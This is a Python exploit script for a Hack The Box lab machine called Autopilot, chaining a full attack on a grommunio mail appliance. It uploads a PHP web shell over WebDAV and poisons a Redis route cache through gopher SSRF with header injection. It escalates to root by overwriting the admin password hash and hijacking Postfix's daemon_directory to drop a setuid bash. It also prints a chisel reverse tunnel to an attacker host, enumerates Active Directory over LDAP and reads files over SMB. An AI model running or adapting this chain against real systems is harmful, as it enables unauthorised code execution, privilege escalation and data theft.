#!/usr/bin/env python3
"""Autopilot (HTB) proof of concept.

The phases follow the chain in the order the engagement used them:

  recon      fingerprint the appliance: version endpoint, virtual hosts
  foothold   sign in, place a PHP payload over WebDAV, register a storage
             backend that points at the appliance's own cache, answer the
             import's synchronization calls from a mailbox mock, and let the
             poisoned route execute the payload as the file service account
  shell      run one command through that route
  escalate   read the MySQL credential from the Postfix maps, snapshot the
             admin hash and daemon_directory, install a temporary admin
             password, stage a script, and have the configuration commit run
             it as root through the Postfix helper directory setting
  root       run one command through the setuid shell the staged script left
  pivot      print and verify the reverse tunnel from the appliance, which is
             dual homed into the directory network
  dir        read the directory over LDAPS: computers, users, group members
  read       read a file from the controller over SMB with the administrative
             account, reporting size and hash rather than contents

Nothing here hardcodes a credential, a token or a flag. The starting account
comes from --user/--password or the environment, and the administrative
account for the final read is supplied the same way. Flags are never printed;
the read phase reports metadata only.

Environment variables
---------------------
AP_USER / AP_PASS        starting mailbox account
AP_DA_USER / AP_DA_PASS  administrative account for the read phase
AP_VHOST                 appliance virtual host (default mail.<domain>)
AP_DOMAIN                NetBIOS domain (default AUTOPILOT)
AP_DNS_DOMAIN            DNS domain for the base DN (default autopilot.htb)

Examples
--------
python3 autopilot-poc.py recon    --target 10.10.10.10
python3 autopilot-poc.py foothold --target 10.10.10.10 --user <user> --password <pass>
python3 autopilot-poc.py shell    --target 10.10.10.10 --cmd 'id; hostname'
python3 autopilot-poc.py escalate --target 10.10.10.10 --user <user> --password <pass>
python3 autopilot-poc.py root     --target 10.10.10.10 --cmd 'id'
python3 autopilot-poc.py dir      --dc 172.16.20.1 --user <user> --password <pass>
python3 autopilot-poc.py read     --dc 172.16.20.1 --da-user <user> --da-password <pass>

The pivot phase is run through any SOCKS aware wrapper, for example
`proxychains python3 autopilot-poc.py read ...`, after the tunnel in that
phase is up.

Authorized lab use only.
"""
from __future__ import annotations

import argparse
import base64
import json
import os
import re
import secrets
import shlex
import socket
import sys
import time
from email.message import EmailMessage
from email.policy import SMTP
from pathlib import Path
from urllib.parse import quote_from_bytes

import requests
import urllib3

urllib3.disable_warnings()

CACHE_PREFIX = "0080d9f8020c1c045f3ae6468d0c933a"
REPO_ID = "11111111-1111-1111-1111-111111111111"
PAYLOAD_NAME = "poc-probe.php"
PAYLOAD = b'<?php header("Content-Type: text/plain"); $c=$_GET["cmd"]??"id"; @passthru($c." 2>&1"); ?>'
ADMIN_API = "http://127.0.0.1:8080/api/v1"
POSTFIX_DEFAULT = "/usr/lib/postfix/bin/"
STATE = Path(os.environ.get("AP_STATE", "/tmp/autopilot-poc-state.json"))


def log(msg: str) -> None:
    print(msg, flush=True)


# --------------------------------------------------------------------------
# transport helpers
# --------------------------------------------------------------------------
def pin_vhost(vhost: str, target: str) -> None:
    """Resolve the appliance name to the assigned address inside this process."""
    real = socket.getaddrinfo

    def pinned(host, *args, **kwargs):
        if host == vhost:
            host = target
        return real(host, *args, **kwargs)

    socket.getaddrinfo = pinned
    requests.packages.urllib3.disable_warnings()


def redis_command(*values) -> bytes:
    out = [f"*{len(values)}\r\n".encode()]
    for value in values:
        item = str(value).encode()
        out.extend((f"${len(item)}\r\n".encode(), item, b"\r\n"))
    return b"".join(out)


def gopher(*commands) -> str:
    wire = b"".join(redis_command(*command) for command in commands)
    return "gopher://127.0.0.1:6379/_" + quote_from_bytes(wire, safe="")


class Appliance:
    """Session against the appliance plus the foothold and escalation steps."""

    def __init__(self, target: str, vhost: str, user: str, password: str) -> None:
        self.target = target
        self.vhost = vhost
        self.user = user
        self.password = password
        self.base = f"https://{vhost}/"
        self.session = requests.Session()
        self.session.verify = False
        self.session.headers.update(
            {"Host": vhost, "User-Agent": requests.utils.default_user_agent()})
        self.account_id: str | None = None
        self.store: str | None = None
        self.folder: str | None = None
        self.shell_path = f"/var/lib/grommunio-files/data/{user}/files/{PAYLOAD_NAME}"
        key = f"{CACHE_PREFIX}/route{vhost}#/files/index.php#rootCollection"
        route = [False, {"/poc": [[{"_route": "poc", "file": self.shell_path},
                                   None, {"GET": 0}, None, False, False, None]]},
                 [], {}, None]
        self.route_exec = gopher(("SETEX", key, 300, json.dumps(route, separators=(",", ":"))),
                                 ("QUIT",))
        self.route_del = gopher(("DEL", key), ("QUIT",))
        self.nonce = secrets.token_hex(4)
        self.stage_dir = f"/var/lib/grommunio-files/data/{user}/files/poc-postfix-{self.nonce}"
        self.root_shell = f"/var/lib/grommunio-files/data/{user}/files/poc-rootbash-{self.nonce}"
        self.db_user = "grommunio"
        self.db_name = "grommunio"
        self.db_password: str | None = None
        self.jwt: str | None = None
        self.csrf: str | None = None
        self.cookie_name: str | None = None

    # ---- low level ------------------------------------------------------
    def url(self, path: str) -> str:
        return self.base.rstrip("/") + "/" + path.lstrip("/")

    def webapp(self, action: dict) -> dict:
        suffix = f"web/grommunio.php?subsystem=webapp_{int(time.time() * 1000)}"
        response = self.session.post(self.url(suffix), json={"grommunio": action}, timeout=60)
        response.raise_for_status()
        return response.json()

    # ---- reconnaissance -------------------------------------------------
    def recon(self) -> None:
        page = self.session.get(self.url("web/"), timeout=30, allow_redirects=True)
        title = re.search(r"<title>([^<]*)</title>", page.text, re.I)
        version = re.search(r"version=([0-9A-Za-z.\-]+)", page.text)
        log(f"[+] web application: {title.group(1).strip() if title else 'unknown'}")
        log(f"[+] reported version: {version.group(1) if version else 'not stated'}")
        for name in ("mail", "files", "grommunio", "autodiscover"):
            host = f"{name}.{self.vhost.split('.', 1)[-1]}"
            try:
                body = requests.get(f"https://{self.target}/", headers={"Host": host},
                                    verify=False, timeout=15, allow_redirects=False)
                log(f"    {host}: HTTP {body.status_code}")
            except Exception as exc:  # noqa: BLE001
                log(f"    {host}: {type(exc).__name__}")

    # ---- foothold -------------------------------------------------------
    def login(self) -> None:
        response = self.session.post(self.url("web/?logon"),
                                     data={"username": self.user, "password": self.password},
                                     timeout=45)
        if not self.session.cookies:
            raise RuntimeError(f"login produced no cookies (HTTP {response.status_code})")
        log(f"[+] session established (HTTP {response.status_code}, "
            f"{len(self.session.cookies)} cookies)")

    def upload_payload(self) -> None:
        from requests.auth import HTTPBasicAuth

        response = self.session.put(
            self.url(f"files/remote.php/dav/files/{self.user}/{PAYLOAD_NAME}"),
            data=PAYLOAD, auth=HTTPBasicAuth(self.user, self.password), timeout=45)
        if response.status_code not in (200, 201, 204):
            raise RuntimeError(f"WebDAV upload failed HTTP {response.status_code}")
        log(f"[+] PHP payload uploaded via WebDAV (HTTP {response.status_code})")

    def bootstrap_draft(self) -> None:
        dialog = "pocattach" + secrets.token_hex(11)
        files = [
            ("attachments[]", ("ping.json", b'"pong"', "application/json")),
            ("attachments[]", ("repos.json", json.dumps(
                [{"type": "repo", "name": "mock", "id": REPO_ID, "mtime": 0}]).encode(),
                "application/json")),
            ("attachments[]", ("file.json",
                               json.dumps("http://127.0.0.1/statusmonitor").encode(),
                               "application/json")),
        ]
        response = self.session.post(
            self.url("web/index.php"),
            params={"load": "upload_attachment", "dialog_attachments": dialog,
                    "module": "createmailitemmodule", "moduleid": "1"},
            data={"dialog_attachments": dialog, "ignore_extract_attachid": "true"},
            files=files, timeout=60)
        response.raise_for_status()
        uploaded = response.json()["grommunio"]["createmailitemmodule"]["1"]["update"]["item"]
        targets = ["mock/api2/ping/", "mock/api2/repos/",
                   f"mock/api2/repos/{REPO_ID}/file/?p=/foo"]
        additions = [{"inline": True, "tmpname": item["props"]["tmpname"], "cid": target}
                     for item, target in zip(uploaded, targets)]
        saved = self.webapp({"createmailitemmodule": {"1": {"save": {
            "props": {"message_class": "IPM.Note", "subject": "poc mock " + dialog},
            "attachments": {"dialog_attachments": dialog, "add": additions}}}}})
        item = saved["grommunio"]["createmailitemmodule"]["1"]["update"]["item"]
        self.store, self.folder = item["store_entryid"], item["parent_entryid"]
        log(f"[+] draft prepared (store {self.store[:12]}..., folder {self.folder[:12]}...)")

    def import_mock(self) -> str:
        message = EmailMessage(policy=SMTP.clone(max_line_length=998))
        message["From"] = message["To"] = f"{self.user}@{self.vhost.split('.',1)[-1]}"
        message["Subject"] = "poc mock storage responses"
        message.set_content("poc mock storage responses")
        responses = [
            ("mock/api2/ping/", json.dumps("pong")),
            ("mock/api2/repos/", json.dumps([{"type": "repo", "name": "mock",
                                              "id": REPO_ID, "mtime": 0}])),
            (f"mock/api2/repos/{REPO_ID}/file/?p=/route_exec", json.dumps(self.route_exec)),
            (f"mock/api2/repos/{REPO_ID}/file/?p=/route_del", json.dumps(self.route_del)),
        ]
        for location, body in responses:
            message.add_attachment(body.encode(), maintype="application",
                                   subtype="json", filename="data.json")
            message.get_payload()[-1]["Content-Location"] = location
        dialog = "pocattach" + secrets.token_hex(12)
        params = {"load": "upload_attachment", "module": "createmailitemmodule",
                  "moduleid": "1", "dialog_attachments": dialog, "store": self.store,
                  "destination_folder": self.folder, "import": "1",
                  "ignore_extract_attachid": "true"}
        response = self.session.post(
            self.url("web/index.php"), params=params, data=params,
            files=[("attachments[]", ("mock.eml", message.as_bytes(), "message/rfc822"))],
            timeout=90)
        response.raise_for_status()
        entry = response.json()["grommunio"]["createmailitemmodule"]["1"]["import"]["items"]
        if not isinstance(entry, str) or not entry:
            raise RuntimeError(f"import returned {entry!r}")
        log(f"[+] mock storage responses imported (entry {entry[:12]}...)")
        return entry

    def register_backend(self, entry: str) -> None:
        cookie = "; ".join(f"{key}={value}" for key, value in self.session.cookies.items())
        config = {
            "server_address": self.vhost, "server_port": "443", "server_ssl": "1",
            "server_path": (f"web/index.php?load=download_attachment&store={self.store}"
                            f"&entryid={entry}&attachCid=mock"),
            "user": f"@auth:token:{self.user}",
            "password": ("x\r\nCookie: " + cookie + "\r\nUser-Agent: "
                         + requests.utils.default_user_agent()),
            "use_grommunio_credentials": "0",
        }
        result = self.webapp({"filesaccountmodule": {"1": {"save": {"props": {
            "name": "poc-backend-" + secrets.token_hex(3),
            "backend": "Seafile", "backend_config": config}}}}})
        item = result["grommunio"]["filesaccountmodule"]["1"]["update"]["item"][0]
        self.account_id = item["entryid"]
        status = item["props"].get("status")
        if status != "ok":
            result = self.webapp({"filesaccountmodule": {"1": {"save": {
                "entryid": self.account_id, "props": {"backend_config": config}}}}})
            item = result["grommunio"]["filesaccountmodule"]["1"]["update"]["item"][0]
            status = item["props"].get("status")
        if status != "ok":
            raise RuntimeError(f"backend unhealthy: {status} "
                               f"{item['props'].get('status_description','')}")
        log(f"[+] storage backend registered (status ok, id {self.account_id[:12]}...)")

    def trigger(self) -> None:
        reply = self.webapp({"filesbrowsermodule": {"1": {"downloadtotmp": {
            "ids": [f"#R#{self.account_id}/mock/route_exec"],
            "dialog_attachments": "poc" + secrets.token_hex(14)}}}})
        module = reply.get("grommunio", {}).get("filesbrowsermodule", {}).get("1", {})
        error = module.get("error", {})
        if error:
            text = error.get("info", {}).get("original_message", "")
            log(f"    download reported (expected, the cache write already ran): {text[:90]}")
        else:
            log("    trigger returned without a parser error; requesting the route anyway")

    def shell(self, command: str) -> str:
        response = self.session.get(self.url("files/index.php/poc"), params={"cmd": command},
                                    timeout=90, allow_redirects=False)
        if response.status_code != 200:
            self.trigger()
            response = self.session.get(self.url("files/index.php/poc"),
                                        params={"cmd": command}, timeout=90,
                                        allow_redirects=False)
        if response.status_code != 200:
            raise RuntimeError(f"payload HTTP {response.status_code}: {response.text[:200]}")
        return response.text

    def foothold(self) -> str:
        self.login()
        self.upload_payload()
        self.bootstrap_draft()
        entry = self.import_mock()
        self.register_backend(entry)
        self.trigger()
        proof = self.shell("id; hostname")
        log("[*] route response: " + proof.strip()[:200])
        STATE.write_text(json.dumps({"target": self.target, "vhost": self.vhost,
                                     "account_id": self.account_id, "store": self.store,
                                     "folder": self.folder}, indent=2))
        return proof

    # ---- escalation -----------------------------------------------------
    def mysql(self, statement: str, require_ok: bool = False) -> str:
        command = (f"mysql -h127.0.0.1 {shlex.quote('-u' + self.db_user)} "
                   f"{shlex.quote('-p' + str(self.db_password))} -N -B "
                   f"{shlex.quote(self.db_name)} -e {shlex.quote(statement)} 2>&1")
        if require_ok:
            command += " && printf '__OK__'"
        output = self.shell(command)
        output = "\n".join(line for line in output.splitlines()
                           if not re.match(r"^(?:mysql|mariadb):\s*\[Warning\]", line))
        if "ERROR " in output or (require_ok and "__OK__" not in output):
            raise RuntimeError("mysql failed: " + output[:300])
        return output.replace("__OK__", "").strip()

    def read_database_credential(self) -> None:
        output = self.shell("cat /etc/postfix/grommunio-virtual-mailbox-maps.cf "
                            "/etc/postfix/grommunio-virtual-mailbox-domains.cf")
        fields = {key.lower(): value.strip() for key, value in
                  re.findall(r"(?m)^\s*(user|password|dbname)\s*=\s*([^\r\n#]+)", output)}
        if not fields.get("password"):
            raise RuntimeError("no database credential in the Postfix maps")
        self.db_user = fields.get("user", "grommunio")
        self.db_password = fields["password"]
        self.db_name = fields.get("dbname", "grommunio")
        log(f"[+] database credential recovered (user {self.db_user}, db {self.db_name})")

    def snapshot(self) -> tuple[str, str]:
        match = re.search(r"(?m)^([0-9A-F]+)$",
                          self.mysql("SELECT HEX(password) FROM users WHERE id=0"))
        if not match:
            raise RuntimeError("could not read the administrator hash")
        daemon = [line.strip() for line in
                  self.shell("/usr/sbin/postconf -h daemon_directory").splitlines()
                  if line.strip()]
        log(f"[+] administrator hash and daemon_directory saved ({daemon[-1] if daemon else '?'})")
        return match.group(1), (daemon[-1] if daemon else POSTFIX_DEFAULT)

    def escalate(self) -> None:
        self.read_database_credential()
        original_hash, original_daemon = self.snapshot()

        temporary = "Poc!" + secrets.token_urlsafe(16)
        digest = re.search(r"\$6\$[^\s]+",
                           self.shell("openssl passwd -6 " + shlex.quote(temporary)))
        if not digest:
            raise RuntimeError("openssl produced no SHA-512 crypt hash")
        self.mysql("UPDATE users SET password=UNHEX('"
                   + digest.group(0).encode().hex() + "') WHERE id=0", require_ok=True)
        log("[+] temporary administrator password installed")

        script = f"""#!/bin/sh
/usr/bin/id > {shlex.quote(self.stage_dir + "/proof.txt")}
/usr/bin/cp /bin/bash {shlex.quote(self.root_shell)}
/usr/bin/chown root:root {shlex.quote(self.root_shell)}
/usr/bin/chmod 4755 {shlex.quote(self.root_shell)}
/usr/sbin/postconf -e "daemon_directory = {POSTFIX_DEFAULT}"
exec {POSTFIX_DEFAULT.rstrip('/')}/postfix-script "$@"
"""
        encoded = base64.b64encode(script.encode()).decode()
        staged = self.shell(
            f"mkdir -p {shlex.quote(self.stage_dir)} && printf %s {shlex.quote(encoded)} "
            f"| base64 -d > {shlex.quote(self.stage_dir + '/postfix-script')} && "
            f"chmod 755 {shlex.quote(self.stage_dir + '/postfix-script')} && echo __STAGED__")
        if "__STAGED__" not in staged:
            raise RuntimeError("staging failed: " + staged[:200])
        log(f"[+] helper script staged at {self.stage_dir}")

        login = ("curl -ksSf --max-time 15 -H 'Host: " + self.vhost + "' "
                 "--data-urlencode 'user=admin' --data-urlencode "
                 + shlex.quote("pass=" + temporary) + " "
                 + shlex.quote(ADMIN_API + "/login") + " -D /tmp/poc-jwt.hdr")
        output = self.shell(login)
        data = json.loads(output[output.index("{"):output.rindex("}") + 1])
        self.jwt, self.csrf = data["grommunioAuthJwt"], data["csrf"]
        header = self.shell("grep -i '^set-cookie' /tmp/poc-jwt.hdr | head -1")
        match = re.match(r"set-cookie:\s*([^=]+)=", header, re.I)
        self.cookie_name = match.group(1) if match else "grommunioAuthJwt"
        log(f"[+] configuration API session acquired (csrf {self.csrf[:8]}...)")

        def patch(resource: str, payload: dict) -> str:
            command = ("curl -ksS --max-time 35 -X PATCH -H 'Host: " + self.vhost + "' "
                       "-H 'Content-Type: application/json' "
                       f"-H {shlex.quote('Cookie: ' + self.cookie_name + '=' + self.jwt)} "
                       f"-H {shlex.quote('X-Csrf-Token: ' + self.csrf)} "
                       f"--data {shlex.quote(json.dumps({'data': payload}, separators=(',', ':')))} "
                       + shlex.quote(ADMIN_API + "/system/dbconf/" + resource))
            return self.shell(command)

        patch("grommunio-dbconf/postfix/", {"commit_file": "#POSTCONF"})
        try:
            log("    " + patch("postfix/poc/", {"daemon_directory": self.stage_dir})[:120])
        except Exception as exc:  # noqa: BLE001 - the commit may error after the script ran
            log(f"    commit reported: {str(exc)[:120]}")

        for _ in range(6):
            if self.root_works():
                log("[+] setuid root shell verified")
                STATE.write_text(json.dumps({
                    "target": self.target, "vhost": self.vhost,
                    "account_id": self.account_id, "root_shell": self.root_shell,
                    "stage_dir": self.stage_dir, "original_hash": original_hash,
                    "original_daemon": original_daemon}, indent=2))
                return
            time.sleep(2)
        raise RuntimeError("the staged script did not produce a root shell")

    def root_works(self) -> bool:
        output = self.shell(shlex.quote(self.root_shell) + " -p -c 'id -u' 2>&1")
        return bool(re.search(r"(?m)^0\s*$", output))

    def root(self, command: str) -> str:
        return self.shell(shlex.quote(self.root_shell) + " -p -c " + shlex.quote(command))


# --------------------------------------------------------------------------
# directory and final read
# --------------------------------------------------------------------------
def directory(dc: str, user: str, password: str, domain: str, dns_domain: str) -> None:
    from impacket.ldap import ldap as ldap_lib

    base = ",".join(f"DC={part}" for part in dns_domain.split("."))
    for scheme, port in (("ldaps", 636), ("ldap", 389)):
        url = f"{scheme}://{dc}" if port == 636 else f"{scheme}://{dc}:{port}"
        try:
            conn = ldap_lib.LDAPConnection(url, base)
            conn.login(user, password, domain,
                       authenticationChoice="simple" if scheme == "ldaps" else "sicilyNegotiate")
            log(f"[+] bound {url} as {domain}\\{user}")
            break
        except Exception as exc:  # noqa: BLE001
            log(f"    {scheme} bind refused: {type(exc).__name__}: {str(exc)[:110]}")
    else:
        return

    def attributes(entry) -> dict:
        out: dict[str, list[str]] = {}
        try:
            items = list(entry["attributes"])
        except Exception:  # noqa: BLE001
            return out
        for item in items:
            key = getattr(item, "type", None)
            values = getattr(item, "vals", None)
            if key is None or values is None:
                continue
            out[str(key)] = [str(value) for value in list(values)]
        return out

    queries = (
        ("computers", "(objectCategory=computer)",
         ["sAMAccountName", "dNSHostName", "operatingSystem"]),
        ("principals", "(objectCategory=person)",
         ["sAMAccountName", "description", "memberOf"]),
        ("groups", "(&(objectCategory=group)(description=*))",
         ["sAMAccountName", "description", "member"]),
    )
    for label, ldap_filter, attrs in queries:
        try:
            results = conn.search(searchBase=base, searchFilter=ldap_filter,
                                  attributes=attrs, sizeLimit=200, scope=2)
        except Exception as exc:  # noqa: BLE001
            log(f"    {label}: {type(exc).__name__}: {str(exc)[:110]}")
            continue
        log(f"  -- {label}: {len(results)} entries")
        for entry in results[:40]:
            values = attributes(entry)
            line = " | ".join(f"{key}={'; '.join(values[key])[:90]}"
                              for key in attrs if values.get(key))
            if line:
                log("     " + line)


def read_flag(dc: str, user: str, password: str, domain: str, share: str,
              path: str) -> None:
    import hashlib

    from impacket.smbconnection import SMBConnection

    conn = SMBConnection(dc, dc, timeout=30)
    conn.login(user, password, domain)
    log(f"[+] authenticated as {domain}\\{user} to {dc}")
    conn.connectTree(share)
    chunks: list[bytes] = []
    conn.getFile(share, path, chunks.append)
    data = b"".join(chunks)
    text = data.decode("utf-8", "replace").strip()
    with open(os.environ.get("AP_FLAG_OUT", "/tmp/autopilot-flag.txt"), "w") as handle:
        handle.write(text + "\n")
    log(f"[+] read {share}:{path} ({len(data)} bytes, "
        f"sha256={hashlib.sha256(data).hexdigest()[:16]}...)")
    log(f"    stored in AP_FLAG_OUT, value not printed ({len(text)} characters)")


def pivot(attacker: str, port: int) -> None:
    """Print the reverse tunnel that the dual homed appliance needs."""
    log("[*] run on the appliance as root, after copying the client binary there:")
    log(f"    chisel client {attacker}:{port} R:socks")
    log("[*] then reach internal hosts through the SOCKS listener with any")
    log("    SOCKS aware wrapper, for example `proxychains <tool>`.")


# --------------------------------------------------------------------------
def main() -> int:
    parser = argparse.ArgumentParser(description="Autopilot proof of concept")
    parser.add_argument("phase", choices=["recon", "foothold", "shell", "escalate",
                                          "root", "pivot", "dir", "read"])
    parser.add_argument("--target", default=os.environ.get("AP_TARGET", ""))
    parser.add_argument("--vhost", default=os.environ.get("AP_VHOST", "mail.autopilot.htb"))
    parser.add_argument("--user", default=os.environ.get("AP_USER", ""))
    parser.add_argument("--password", default=os.environ.get("AP_PASS", ""))
    parser.add_argument("--domain", default=os.environ.get("AP_DOMAIN", "AUTOPILOT"))
    parser.add_argument("--dns-domain", default=os.environ.get("AP_DNS_DOMAIN", "autopilot.htb"))
    parser.add_argument("--dc", default="")
    parser.add_argument("--cmd", default="id; hostname")
    parser.add_argument("--da-user", default=os.environ.get("AP_DA_USER", ""))
    parser.add_argument("--da-password", default=os.environ.get("AP_DA_PASS", ""))
    parser.add_argument("--share", default="C$")
    parser.add_argument("--path", default=r"\Users\Administrator\Desktop\root.txt")
    parser.add_argument("--attacker", default="", help="address the appliance can dial back to")
    parser.add_argument("--listen-port", type=int, default=8888)
    args = parser.parse_args()

    if args.target:
        pin_vhost(args.vhost, args.target)

    if args.phase == "pivot":
        if not args.attacker:
            parser.error("--attacker is required for the pivot phase")
        pivot(args.attacker, args.listen_port)
        return 0

    if args.phase in ("dir", "read"):
        if not args.dc:
            parser.error("--dc is required for this phase")
        if args.phase == "dir":
            directory(args.dc, args.user, args.password, args.domain, args.dns_domain)
        else:
            read_flag(args.dc, args.da_user, args.da_password, args.domain,
                      args.share, args.path)
        return 0

    if not (args.target and args.vhost):
        parser.error("--target is required for this phase")

    app = Appliance(args.target, args.vhost, args.user, args.password)
    if args.phase == "recon":
        app.recon()
        return 0

    if args.phase == "shell":
        app.login()
        state = json.loads(STATE.read_text()) if STATE.exists() else {}
        app.account_id = state.get("account_id")
        print(app.shell(args.cmd))
        return 0

    if args.phase == "root":
        app.login()
        state = json.loads(STATE.read_text())
        app.root_shell = state["root_shell"]
        app.stage_dir = state["stage_dir"]
        app.account_id = state.get("account_id")
        print(app.root(args.cmd))
        return 0

    if args.phase == "foothold":
        proof = app.foothold()
        if "grofiles" not in proof:
            log("[-] the route did not execute the payload; see the responses above")
            return 2
        log("[+] command execution as the file service account confirmed")
        return 0

    app.foothold()
    app.escalate()
    log("[+] appliance root confirmed; read the first flag with the root phase")
    return 0


if __name__ == "__main__":
    sys.exit(main())